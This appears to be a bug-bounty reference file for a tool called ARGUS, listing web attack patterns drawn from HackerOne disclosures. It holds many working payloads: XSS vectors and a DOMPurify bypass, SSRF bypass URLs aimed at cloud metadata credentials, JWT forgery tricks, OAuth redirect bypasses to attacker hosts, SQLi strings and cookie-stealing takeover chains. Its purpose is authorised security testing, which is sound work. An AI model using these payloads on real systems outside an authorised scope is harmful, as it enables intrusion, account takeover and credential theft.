# ARGUS — HackerOne Disclosed Report Patterns

Real-world vulnerability patterns extracted from public HackerOne disclosures.
Use these to calibrate what actually gets accepted and paid, not just what scanners find.

---

## SSRF Patterns (High frequency on H1)

### Pattern: SSRF via webhook/import URL
```
Trigger: Any feature that fetches a URL server-side
  - Import from URL (images, feeds, documents)
  - Webhook URL configuration
  - PDF/screenshot generators
  - "Embed" or "preview" features
  - Avatar URL fetching
  - Git repository import

Common bypass when basic SSRF blocked:
  - Redirect chain: attacker.com → 169.254.169.254
  - DNS rebinding: first resolves to allowed IP, then to 169.254...
  - IPv6: http://[::ffff:169.254.169.254]/
  - Decimal IP: http://2130706433/ (127.0.0.1)
  - 0x7f000001 (hex), 0177.0.0.1 (octal)
  - url.replace(".", "") → not done on all parsers

H1 impact that gets paid:
  - AWS metadata → credentials → account takeover
  - Internal service access (Redis, Elasticsearch, MongoDB)
  - Port scanning internal network
  - Reading internal configuration files
```

### Pattern: SSRF to RCE via metadata credentials
```
Attack chain (gets Critical payouts $10k+):
1. SSRF to http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE
2. Extract: AccessKeyId, SecretAccessKey, Token
3. Use credentials to access S3, ECR, Secrets Manager
4. If Lambda execution role: invoke Lambda, read code
5. If EC2 instance profile: access RDS, internal APIs

Report must show: actual credentials retrieved (redacted in report),
demonstrate access to one additional resource as proof of impact.
```

---

## IDOR Patterns

### Pattern: UUID/GUID is not protection
```
Common mistake: switching sequential IDs (1, 2, 3) to UUIDs thinking it prevents IDOR
Reality: if endpoint doesn't check authorization, UUID ≠ security

Test: Create resource as User A → note UUID
      Access UUID as User B (different account, different org)
      
Highest-value IDOR targets:
  - Billing/payment information
  - Private messages/conversations  
  - Personally identifiable information
  - Internal business documents
  - Other companies' data in SaaS (tenant isolation failures)
```

### Pattern: Indirect object reference via export/download
```
# Many apps expose IDOR only on export endpoints
GET /api/reports/export?report_id=1234  → downloads other user's report
GET /api/invoices/download/5678        → access other org's invoice
POST /api/data/export {"user_id": 9999} → extract any user's data

H1 tip: Check all PDF/CSV/Excel export endpoints — auth is often forgotten
```

### Pattern: Mass assignment leading to IDOR
```
# App shows only subset of object fields in UI
PUT /api/user/profile
{"name": "test", "email": "test@test.com"}
→ Add hidden field: {"name": "test", "email": "test@test.com", "role": "admin"}
→ Or: {"name": "test", "organization_id": 9999}
```

---

## XSS Patterns (H1 bread and butter)

### Pattern: Stored XSS via markdown/rich text
```
# Many apps use markdown renderers with unsafe configurations
Payload vectors:
  - [click me](javascript:alert(document.domain))
  - ![x](x onerror=alert(1))
  - <details open ontoggle=alert(1)>
  - \`\`\`javascript\nalert(1)\`\`\` → if rendered as runnable
  
# mXSS (mutation XSS) via HTML sanitizers
# Input: <noscript><p title="</noscript><img src=x onerror=alert(1)>">
# DOMPurify < 2.4.0 bypass: <math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=alert(1)>">
```

### Pattern: DOM XSS via postMessage
```javascript
// Vulnerable app:
window.addEventListener("message", function(e) {
    document.getElementById("content").innerHTML = e.data;  // ← Sink
});

// Attack (hosted on attacker site):
let target = window.open("https://victim.com/page");
target.postMessage("<img src=x onerror=alert(document.cookie)>", "*");

// H1 tip: Search for postMessage in JS, trace data flow to innerHTML/eval/document.write
```

### Pattern: XSS via file upload filename
```
# Upload file with XSS in filename:
"><img src=x onerror=alert(1)>.jpg
# If filename reflected in download link or error message → XSS

# SVG upload XSS
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.domain)</script>
</svg>
# If SVG served with Content-Type: image/svg+xml → XSS
# Should be: application/octet-stream or Content-Disposition: attachment
```

---

## Authentication Bypass Patterns

### Pattern: JWT none algorithm
```
# Decode JWT: header.payload.signature
# Modify header: {"alg": "none"}
# Remove signature: token.endswith(".")
# Many old libraries accept this

# Also try: "ALG": "NONE", "alg": "None", "alg": "nOnE"

# RS256 → HS256 downgrade:
# If server uses public key to verify RS256,
# forge token with HS256 signed using public key as HMAC secret
```

### Pattern: Password reset token predictability
```
# Weak tokens:
  - MD5/SHA1 of email + timestamp
  - Base64 of email
  - Sequential numbers
  - Same token reused

# Test: Request reset twice → compare tokens
# If token #2 is predictable from token #1 → critical

# Timing: if token is HMAC(email, server_time) → enumerate timestamps
```

### Pattern: OAuth misconfiguration
```
# Redirect URI validation bypass:
  registered: https://app.com/callback
  attack: https://app.com/callback@attacker.com
  attack: https://app.com.attacker.com
  attack: https://app.com/callback?redirect=https://attacker.com
  attack: https://attacker.com#https://app.com (fragment)

# State parameter CSRF:
  If state is static or missing → CSRF on OAuth flow
  → Force victim to link attacker's social account to victim's app account
  → Account takeover

# Token leakage in Referer:
  After redirect to callback?code=XXX,
  if page loads external JS → Referer header includes code
```

---

## SQL Injection Patterns

### Pattern: Second-order SQLi
```
# Input stored safely, executed dangerously later
# Step 1: Register username as: admin'--
# Step 2: When app generates SQL using that stored username:
#   SELECT * FROM users WHERE username='admin'--' → valid SQLi

# Common locations:
#   - Username used in later queries
#   - Profile fields used in reports/exports
#   - Search history / saved searches
```

### Pattern: SQLi in uncommon parameters
```
# Scanner-missed locations:
  - Cookie values: Cookie: session=eyJ...; user_id=1 OR 1=1
  - HTTP headers: X-User-ID: 1 UNION SELECT ...
  - JSON nested: {"filter": {"id": "1 OR 1=1"}}
  - GraphQL args: { user(id: "1'") }
  - XML/SOAP body
  - File upload metadata (EXIF injected into filename processing)
```

---

## Business Logic Patterns (H1 High-Value)

### Pattern: Referral/affiliate abuse
```
# Self-referral: use different email/account for referred account
# Fake referrals: automate account creation at scale
# Credit never expires: accumulate indefinitely then cash out
# Circular referral: A refers B, B refers A
```

### Pattern: 2FA bypass via response manipulation
```
# Intercept POST /verify-otp
# Change response: {"success": false} → {"success": true}
# Or change redirect to dashboard directly after failed OTP
# Or: skip OTP step by directly hitting /dashboard (no server check)
```

### Pattern: Account takeover via email change without verification
```
1. Change email to attacker@attacker.com
2. If old email receives "confirm change" link → requires attacker to clich
   BUT: some apps change email immediately, send confirmation to new address
   → If you control new address → ATO
   
Also: change email, delete account, re-register with that email
      → Some apps re-link old account data to new registration
```

---

## Common High-Payout Bug Chains

### Chain 1: Subdomain takeover → Stored XSS → Account Takeover
```
1. Find dangling CNAME: app.victim.com → victim.s3.amazonaws.com (bucket deleted)
2. Register the S3 bucket → host malicious page
3. CORS wildcard or document.domain → XSS on victim.com via subdomain
4. Steal session cookies → ATO
Payout: $5k–$20k (Critical)
```

### Chain 2: IDOR + API Key → Full Account Compromise
```
1. IDOR on /api/users/{id}/api-key → retrieve another user's API key
2. API key grants full account access
3. Demonstrate data exfil / actions as victim
Payout: $3k–$10k (High–Critical)
```

### Chain 3: SSRF → Internal Service → Credentials → RCE
```
1. SSRF via webhook URL
2. Access internal Elasticsearch (no auth): GET http://10.0.0.5:9200/_cat/indices
3. Find credentials in Elasticsearch documents
4. Use credentials on exposed admin panel
5. Admin panel allows code execution
Payout: $15k–$50k (Critical)
```

---

## H1 Triage Tips

**What gets triaged fast:**
- Clear reproduction steps (numbered)
- Video PoC or screenshots at each step
- Impact statement tied to real data
- Not a theoretical attack — show actual data accessed

**Common duplicates to avoid:**
- Self-XSS (affects only yourself)
- Missing security headers without proof of exploitation
- Username enumeration without further impact
- Clickjacking without sensitive action on the page
- SSL issues on out-of-scope subdomains

**What boosts payout:**
- Chain multiple lower-severity bugs into Critical
- Show impact on real accounts (use your own test accounts)
- Provide root-cause analysis and suggested fix
- Demonstrate business impact in dollar terms
